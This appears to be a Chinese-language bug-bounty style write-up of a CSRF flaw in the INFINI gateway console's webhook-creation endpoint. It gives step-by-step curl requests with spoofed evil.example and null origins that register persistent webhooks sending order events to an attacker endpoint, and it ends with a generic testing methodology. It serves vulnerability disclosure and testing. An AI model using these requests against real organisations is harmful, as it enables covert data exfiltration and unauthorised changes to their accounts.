# INFINI gateway console 创建 webhook 端点：缺失 CSRF / Origin / Content-Type 校验

## 一句话

`POST /console/organization/api/v1/developer/webhooks/` 既不校验 Origin/Referer、无 CSRF token、
也不校验 Content-Type —— 浏览器免预检的 `text/plain`（JSON 走私）、`Origin: null`、
`application/x-www-form-urlencoded` 三种简单请求，携带受害者组织 Admin 会话都能建出一条
指向攻击者端点的**持久**事件订阅（`events:["order.create"]`），回读可见。
唯一门禁是建面会向该组织邮箱发一个 `type=23` 验证码，单次消费且核验侧绑定组织邮箱，
攻击者网页自身拿不到 —— 这是当前无法端到端闭合为纯 CSRF 的原因，故定 low。

- 类别：未授权写面 / CSRF（借用受害者会话完成未授权状态变更）
- 同族第二条：`POST /organization/workflow/definitions` 漏 `approval_rules.manage` 权限门 + 同款 text/plain CSRF
  （见 `infini-gateway-workflow-definitions-post-missing-perm-and-cs`）

## 前置条件

1. 目标组织 **Admin** 的会话：`Authorization: Bearer <token>`（或 `Cookie: access_token=<JWT>`）。
2. 一次投递到**该组织邮箱**的 `type=23` 邮箱验证码（`PaymentCreateWebhook`）。
   - 攻击者网页不能自持；需要钓鱼/邮件泄露/社工拿到，这一段是漏洞闭合的缺口。
   - 码单次消费，三个形态测试必须各用一个新码。
3. 能访问 `gateway.infini.money`（可能挂 Cloudflare，带完整 Chrome 头更稳）。

## 第 0 步：回读基线（必做）

```bash
curl -sS 'https://gateway.infini.money/console/organization/api/v1/developer/webhooks' \
  -H 'Authorization: Bearer <ORG_ADMIN_TOKEN>'
```

期望：

```json
{"code":0,"message":"","data":{"webhooks":[],"total":0}}
```

> 没有「空列表基线」就不要下"落库成功"的结论 —— 平台存在大量返回 `code:0 data:null` 的空桩路径。

## 第 1 步：取得 type=23 验证码（确认码型）

```bash
curl -sS -X POST 'https://gateway.infini.money/portal/organization/gen-email-verification-code' \
  -H 'Authorization: Bearer <ORG_ADMIN_TOKEN>' \
  -H 'Content-Type: application/json' \
  --data '{"email":"<组织邮箱>","type":23}'
```

期望 `200 {"code":0,"message":"","data":null}`，组织邮箱收到 6 位数字码。
`type` 码值对应关系里 **PaymentCreateWebhook = 23**（同族的其它敏感写面码型可以顺手枚举）。

## 第 2/3 步：三种简单请求形态（浏览器均免 preflight）

### a. JSON 走私 + 伪造 Origin

`fetch(url, {method:'POST', headers:{'Content-Type':'text/plain'}, body:'{"url":...}'})`
在浏览器里属简单请求，不会触发 OPTIONS 预检。

```bash
curl -sS -i -X POST 'https://gateway.infini.money/console/organization/api/v1/developer/webhooks/' \
  -H 'Authorization: Bearer <ORG_ADMIN_TOKEN>' \
  -H 'Content-Type: text/plain' \
  -H 'Origin: https://evil.example' \
  -H 'Referer: https://evil.example/' \
  --data '{"url":"https://<attacker-endpoint>/csrf-tp","events":["order.create"],"code":"<CODE_1>"}'
```

实测回显：

```json
{"code":0,"message":"","data":{"webhook_id":"dec21669-...","url":"https://<attacker-endpoint>/csrf-tp",
 "events":["order.create"],"status":1}}
```

### b. `Origin: null`（data: / sandbox iframe）

同 a，只把 Origin 换成 `null`：

```bash
-H 'Content-Type: text/plain' -H 'Origin: null'
```

实测：`200 {"code":0,...,"webhook_id":"fead4ea5-..."}` —— 服务端对 `null` 源同样放行。

### c. `application/x-www-form-urlencoded`（HTML `<form>` 天然可用，连 JS 都不要）

```bash
curl -sS -i -X POST 'https://gateway.infini.money/console/organization/api/v1/developer/webhooks/' \
  -H 'Authorization: Bearer <ORG_ADMIN_TOKEN>' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://evil.example' \
  --data 'url=https://<attacker-endpoint>/csrf-form&events=order.create&code=<CODE_3>'
```

实测：`200 {"code":0,...,"webhook_id":"b886a7b5-..."}` —— 说明服务端接受**非 JSON 体**，
`<form>` 直接提交即可，无需任何脚本。

## 第 4 步：回读确认真实落库

```bash
curl -sS 'https://gateway.infini.money/console/organization/api/v1/developer/webhooks' \
  -H 'Authorization: Bearer <ORG_ADMIN_TOKEN>'
```

实测：列表 4 条（3 条上述 + 1 条正常建面），三条的 `url` 均指向攻击者自控 https 端点，
`events=["order.create"]`，`status=1`。→ 不是回显假成功，是持久化订阅。

## 第 5 步：门禁对照（定级依据）

```bash
# 用投递到【外部邮箱】的 type=23 码
--data '{"url":"https://<attacker-endpoint>/x","events":["order.create"],"code":"<CODE_FROM_EXTERNAL_MAIL>"}'
```

实测：`200 {"code":53,"message":"validate email fail"}`。
已消费码复用 → 同 `code53`。

⇒ 码**单次消费**且**核验侧绑定组织邮箱**。攻击者自控网页无法获得该码，
纯 CSRF 链条在此断开；一旦受害者组织邮箱验证码经钓鱼/邮件泄露被获知，即可在任意网页内静默完成建面。

## 判据速记

成立 = ① `Content-Type: text/plain` + 任意 `Origin` 的 POST 返回 `code:0`；
② 换 `Origin: null` 同 200；③ `form-urlencoded` 同 200；
④ GET 列表回读到对应 `webhook_id` 且 `url` 指向自控端点。
只有 ①②③ 没有 ④ → 可能命中空桩/回显假成功，不算成立。

## 影响边界（别过度声称）

- 真实增量：受害组织后续的 `order.create`（及可订阅的其它事件）会被 POST 到攻击者端点，
  属**持续数据外泄通道**；比一次性写面更值钱，因为无需要保持会话。
- 未放大为「直接盗资金」：webhook 只做事件通知，不回传敏感凭据；且建面有邮箱码门。
- 本轮**未执行**真实 `order.create` 触发、未观测投递落地，故不能声称"事件已外泄"，按 low 定级。
- 若目标组织把 webhook 指向内部地址，还可尝试 ssrf 面（另条线验证，不要混谈）。

## 通用迁移

对任何「建外部回连地址」的写接口（`webhooks`、`api-keys`、`callback/notify_url`、OAuth `redirect_uri`）：
1. 先 GET 列表做基线；
2. 同一 body 依次用 `text/plain`、`Origin: null`、`form-urlencoded` 三形态各打一次；
3. 每次回读列表，验证真实持久化；
4. `OPTIONS` 看 `Access-Control-Allow-*`：无 ACAO ⇒ 盲 CSRF（写得到、读不到）；
5. 找该写面的二次校验（邮箱码/短信码/密码），确认它是绑定受害者本人还是可绕 —— 这一步决定 low 还是 high。
